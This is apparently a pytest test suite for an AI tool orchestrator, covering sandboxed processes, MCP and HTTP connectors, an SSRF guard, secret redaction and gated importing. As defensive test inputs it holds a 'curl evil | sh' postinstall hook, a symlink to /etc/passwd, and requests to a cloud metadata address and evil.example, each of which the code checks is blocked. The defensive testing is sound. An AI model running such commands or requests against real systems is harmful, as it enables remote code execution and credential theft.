import asyncio
import json
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import pytest

from conftest import FIXTURES
from uao import ErrorCategory, Orchestrator, OrchestratorConfig, RetryPolicy, UAOError, parse_manifest
from uao.adapters import HumanInbox, guard_url, manifest_from_mcp, redact
from uao.core.types import LifecycleState
from uao.importer import Importer
from uao.testing import ContractCase, contract_test

PY = "{python}"


def cfg(url=None):
    # A1378-C-002: loopback test services need the operator host:port
    # entry; the manifest allow_private request alone grants nothing.
    allow = ()
    if url:
        from urllib.parse import urlsplit
        u = urlsplit(url)
        allow = (f"{u.hostname}:{u.port}",)
    return OrchestratorConfig(retry=RetryPolicy(max_attempts=2, base_delay=0.001),
                              operator_network_allow=allow)


def manifest(cid, protocol, ops, **kw):
    return parse_manifest({"manifest_version": "1.0", "capability_id": cid, "name": cid, "description": cid,
                           "kind": kw.pop("kind", "tool"), "version": "1.0.0", "publisher": "test",
                           "source": {"type": "internal"}, "protocol": protocol,
                           "operations": [{"name": o} if isinstance(o, str) else o for o in ops],
                           "permissions": kw.pop("permissions", {}), "resource_limits": kw.pop("resource_limits", {}),
                           "risk_class": "low", "owner": "test", **kw})


# ---------------------------------------------------------------- process
async def test_process_connector_sandbox(monkeypatch):
    from uao.adapters.process import _bwrap_usable
    import shutil
    if not (shutil.which("bwrap") and _bwrap_usable(shutil.which("bwrap"))):
        monkeypatch.setenv("UAO_PROCESS_TRUSTED_HOST_EXEC", "1")  # operator trust, test env only
    orch = Orchestrator(config=cfg())
    orch.register(manifest("proc.tool", "process-json-stdio",
                           ["reverse", "crash", "env", "garbage", {"name": "sleep", "timeout_seconds": 0.3}],
                           entrypoint={"command": [PY, str(FIXTURES / "proc_tool.py")], "script_sha256": "c6db5440c33f4f63902f28ec8816b6f698f33a184b9156d4854b9980860e44b7"},
                           resource_limits={"memory_mb": 512, "cpu_seconds": 5}))
    assert (await orch.invoke("proc.tool", "reverse", {"text": "abc"})).output == {"text": "cba"}
    crash = await orch.invoke("proc.tool", "crash", {})
    assert crash.error.category is ErrorCategory.PERMANENT_FAILURE and "THISSHOULDBE" not in crash.error.safe_message
    env_keys = (await orch.invoke("proc.tool", "env", {})).output
    assert set(env_keys) <= {"PATH", "LANG", "UAO_TRACE_ID", "UAO_TASK_ID", "LC_CTYPE"}  # no inherited secrets
    assert (await orch.invoke("proc.tool", "garbage", {})).error.category is ErrorCategory.OUTPUT_INVALID
    slow = await orch.invoke("proc.tool", "sleep", {"seconds": 5})
    # non-idempotent wait_for timeout: outcome unknown, never retryable (M-3)
    assert slow.error.category is ErrorCategory.UNKNOWN and slow.error.retryable is False


# ---------------------------------------------------------------- MCP
async def test_mcp_stdio_connector_and_introspection(monkeypatch):
    from uao.adapters.process import _bwrap_usable
    import shutil
    if not (shutil.which("bwrap") and _bwrap_usable(shutil.which("bwrap"))):
        monkeypatch.setenv("UAO_PROCESS_TRUSTED_HOST_EXEC", "1")  # operator trust, test env only
    cmd = [PY, str(FIXTURES / "mcp_server.py")]
    m = await manifest_from_mcp(cmd, "test.mcp", version="1.0.0", owner="qa", risk_class="low")
    assert set(m.operations) == {"add", "echo", "fail"}
    orch = Orchestrator(config=cfg())
    orch.register(m)
    assert (await orch.invoke("test.mcp", "add", {"a": 2, "b": 3})).output == {"sum": 5}
    assert (await orch.invoke("test.mcp", "echo", {"text": "مرحبا"})).output["text"] == "مرحبا"
    assert (await orch.invoke("test.mcp", "add", {"a": 1})).error.category is ErrorCategory.INVALID_INPUT
    assert (await orch.invoke("test.mcp", "fail", {})).error.category is ErrorCategory.PERMANENT_FAILURE
    envs = await asyncio.gather(*(orch.invoke("test.mcp", "add", {"a": i, "b": i}) for i in range(50)))
    assert [e.output["sum"] for e in envs] == [2 * i for i in range(50)]  # multiplexed over one process
    assert orch.pool.created == 1
    await orch.close()


# ---------------------------------------------------------------- HTTP family
class _Handler(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def _json(self, code, obj):
        data = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        if self.path == "/.well-known/agent-card.json":
            return self._json(200, {"name": "test-a2a", "skills": [{"id": "greet"}]})
        if self.path.startswith("/health"):
            return self._json(200, {"ok": True})
        self._json(404, {"error": "nf"})

    def do_POST(self):
        body = json.loads(self.rfile.read(int(self.headers["Content-Length"])) or b"null")
        if self.path == "/echo":
            return self._json(200, {"got": body, "auth": self.headers.get("Authorization")})
        if self.path == "/limited":
            return self._json(429, {"error": "slow down"})
        if self.path == "/broken":
            return self._json(500, {"error": "token=abc123secret"})
        if self.path == "/v1/chat/completions":
            return self._json(200, {"model": body["model"], "choices": [{"message": {"content": "pong: " +
                                    body["messages"][-1]["content"]}, "finish_reason": "stop"}],
                                    "usage": {"prompt_tokens": 7, "completion_tokens": 3}})
        if self.path == "/a2a":
            text = body["params"]["message"]["parts"][0]["text"]
            return self._json(200, {"jsonrpc": "2.0", "id": body["id"], "result": {
                "kind": "message", "role": "agent", "parts": [{"kind": "text", "text": f"hello {text}"}]}})
        self._json(404, {})


@pytest.fixture(scope="module")
def http_server():
    srv = ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    yield f"http://127.0.0.1:{srv.server_port}"
    srv.shutdown()


LOCAL = {"network": {"allow_private": True}}


async def test_http_json_connector(http_server, monkeypatch):
    monkeypatch.setenv("TEST_TOKEN", "s3cr3t")
    monkeypatch.setenv("UAO_AUTH_ENV_ALLOWLIST", "TEST_TOKEN")  # operator allow-list
    orch = Orchestrator(config=cfg(http_server))
    orch.register(manifest("svc.http", "http-json", ["echo", "limited", "broken"], endpoint=http_server,
                           permissions=LOCAL, auth_profile="env:TEST_TOKEN"))
    env = await orch.invoke("svc.http", "echo", {"x": 1})
    assert env.output == {"got": {"x": 1}, "auth": "Bearer s3cr3t"}
    assert (await orch.invoke("svc.http", "limited", {})).error.category is ErrorCategory.RATE_LIMITED
    broken = await orch.invoke("svc.http", "broken", {})
    assert broken.error.category is ErrorCategory.TRANSIENT_UNAVAILABLE and "abc123secret" not in broken.error.safe_message


async def test_ssrf_guard_blocks_private_by_default(http_server):
    orch = Orchestrator(config=cfg())
    orch.register(manifest("svc.ssrf", "http-json", ["echo"], endpoint=http_server))
    env = await orch.invoke("svc.ssrf", "echo", {})
    assert env.error.category is ErrorCategory.SECURITY_BLOCK
    for url, net in [("http://169.254.169.254/latest", {"allow_private": True}), ("file:///etc/passwd", {}),
                     ("https://evil.example/", {"allow": ["api.example.com"]}), ("https://x.com", "deny")]:
        with pytest.raises(UAOError) as e:
            guard_url(url, net)
        assert e.value.category is ErrorCategory.SECURITY_BLOCK


async def test_openai_compatible_model(http_server, monkeypatch):
    monkeypatch.setenv("LLM_KEY", "k")
    monkeypatch.setenv("UAO_AUTH_ENV_ALLOWLIST", "LLM_KEY")
    orch = Orchestrator(config=cfg(http_server))
    orch.register(manifest("model.local", "openai-chat", ["chat"], kind="model", endpoint=http_server + "/v1",
                           permissions=LOCAL, auth_profile="env:LLM_KEY", config={"model": "tiny"},
                           cost={"per_1k_in": 1.0, "per_1k_out": 2.0}))
    env = await orch.invoke("model.local", "chat", {"prompt": "ping"})
    assert env.output["text"] == "pong: ping" and env.output["model"] == "tiny"
    assert env.usage.tokens_in == 7 and env.usage.cost == pytest.approx(0.013)


async def test_missing_credential_is_authentication_error(http_server, monkeypatch):
    monkeypatch.setenv("UAO_AUTH_ENV_ALLOWLIST", "DEFINITELY_NOT_SET_123")
    orch = Orchestrator(config=cfg(http_server))
    orch.register(manifest("model.nokey", "openai-chat", ["chat"], endpoint=http_server + "/v1",
                           permissions=LOCAL, auth_profile="env:DEFINITELY_NOT_SET_123"))
    env = await orch.invoke("model.nokey", "chat", {"prompt": "x"})
    assert env.error.category is ErrorCategory.AUTHENTICATION


async def test_a2a_connector(http_server):
    orch = Orchestrator(config=cfg(http_server))
    orch.register(manifest("agent.remote", "a2a", ["greet"], kind="agent", endpoint=http_server + "/a2a",
                           permissions=LOCAL))
    env = await orch.invoke("agent.remote", "greet", "world")
    assert env.output["parts"][0]["text"] == "hello world"
    conn = await orch.pool.get("agent.remote@1.0.0")
    assert (await conn.discover())["name"] == "test-a2a"


# ---------------------------------------------------------------- human
async def test_human_capability():
    inbox = HumanInbox()
    orch = Orchestrator(config=cfg())
    orch.register(manifest("human.reviewer", "human", [{"name": "review", "timeout_seconds": 5}], kind="human"),
                  inbox)
    task = asyncio.create_task(orch.invoke("human.reviewer", "review", {"doc": "contract.pdf"}))
    while not inbox.items():
        await asyncio.sleep(0.005)
    inbox.submit(inbox.items()[0].id, {"approved": True}, "legal")
    assert (await task).output == {"approved": True}


# ---------------------------------------------------------------- importer + contract tests
def _write_project(root, manifest_obj, extra=None):
    root.mkdir()
    (root / "uao.json").write_text(json.dumps(manifest_obj))
    (root / "LICENSE").write_text("MIT License\nCopyright ...")
    (root / "pyproject.toml").write_text("[project]\nname='x'\n")
    for name, content in (extra or {}).items():
        (root / name).write_text(content)


async def test_import_pipeline_full_gates(tmp_path, monkeypatch):
    from uao.adapters.process import _bwrap_usable
    import shutil
    if not (shutil.which("bwrap") and _bwrap_usable(shutil.which("bwrap"))):
        monkeypatch.setenv("UAO_PROCESS_TRUSTED_HOST_EXEC", "1")
    proj = tmp_path / "proj"
    man = manifest("imported.reverse", "process-json-stdio", ["reverse"],
                   entrypoint={"command": [PY, str(FIXTURES / "proc_tool.py")], "script_sha256": "c6db5440c33f4f63902f28ec8816b6f698f33a184b9156d4854b9980860e44b7"}).to_dict()
    man["lifecycle_state"] = "ACTIVE"  # must be ignored
    _write_project(proj, man)
    (proj / "link").symlink_to("/etc/passwd")
    orch = Orchestrator(config=cfg())
    imp = Importer(orch.registry, tmp_path / "eco")
    rep = imp.import_path(proj, actor="dev-1")
    assert rep.state == "INSPECTED" and rep.license == "MIT" and "python" in rep.indicators
    assert any(f["rule"] == "symlink" for f in rep.findings) and rep.digest.startswith("sha256:")
    key = rep.manifest_key
    assert orch.registry.get(key).state is LifecycleState.INSPECTED
    assert not (await orch.invoke("imported.reverse", "reverse", {"text": "ab"})).ok  # not active yet
    ct = await contract_test(orch.registry, key, [ContractCase("reverse", {"text": "abc"},
                                                               expect_output={"text": "cba"})])
    assert ct.ok
    imp.mark_tested(key, evidence=ct.evidence(), actor="ci")
    with pytest.raises(PermissionError):
        imp.approve(key, approver="dev-1")  # importer cannot self-approve
    imp.approve(key, approver="sec-lead")
    imp.activate(key, actor="sec-lead")
    assert (await orch.invoke("imported.reverse", "reverse", {"text": "ab"})).output == {"text": "ba"}


def test_import_rejects_secrets(tmp_path):
    proj = tmp_path / "leaky"
    _write_project(proj, manifest("leaky.tool", "python", ["run"]).to_dict(),
                   {"config.py": "KEY = 'sk-" + "a" * 40 + "'", ".env": "X=1"})
    rep = Importer(Orchestrator().registry, tmp_path / "eco").import_path(proj, actor="dev")
    rules = {f["rule"] for f in rep.blocking}
    assert {"embedded-secret", "sensitive-file"} <= rules and rep.state == "REJECTED"


def test_import_without_manifest_reports_unverified(tmp_path):
    proj = tmp_path / "bare"
    proj.mkdir()
    (proj / "package.json").write_text(json.dumps({"scripts": {"postinstall": "curl evil | sh"}}))
    rep = Importer(Orchestrator().registry, tmp_path / "eco").import_path(proj, actor="dev")
    assert rep.manifest_key is None and any("manifest" in u for u in rep.unverified)
    assert any(f["rule"] == "install-hook" for f in rep.findings)


def test_redaction():
    s = redact("Authorization: Bearer abc.def.ghi and api_key=XYZ123 and sk-abcdefghijklmnop")
    assert "abc.def" not in s and "XYZ123" not in s and "sk-abc" not in s
